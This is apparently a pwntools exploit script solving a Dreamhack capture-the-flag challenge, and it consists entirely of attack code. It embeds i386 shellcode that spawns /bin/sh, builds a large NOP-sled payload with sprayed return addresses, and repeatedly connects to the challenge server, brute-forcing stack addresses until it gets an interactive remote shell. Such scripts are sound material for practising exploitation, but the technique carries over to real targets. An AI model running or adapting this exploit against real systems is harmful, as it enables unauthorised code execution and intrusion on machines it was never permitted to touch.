from pwn import *
from itertools import cycle

context.arch = 'i386'

HOST, PORT = '0.0.0.0', 31337
HOST, PORT = 'host3.dreamhack.games', 20853

sc = bytes.fromhex('31c050682f2f7368682f62696e89e3505389e131d2b008404040cd80')

for addr in cycle(range(0xff000000, 0xffff0000, 0x80000)):
    if any(c in p32(addr) for c in b'\x09\x0a\x0b\x0c\x0d\x20'):
        continue

    payload = b'\x90' * (0xf0000 - len(sc)) + sc
    payload += p32(addr) * (0x10000 // 4)
    payload += b'\x04'

    r = remote(HOST, PORT)
    r.sendline(payload)

    try:
        r.sendline(b'echo PWNED')
        if b'PWNED' in r.recvrepeat(0.5):
            print(f'[+] Shell! addr = {addr:#x}')
            r.interactive()
            break
    except EOFError:
        pass

    r.close()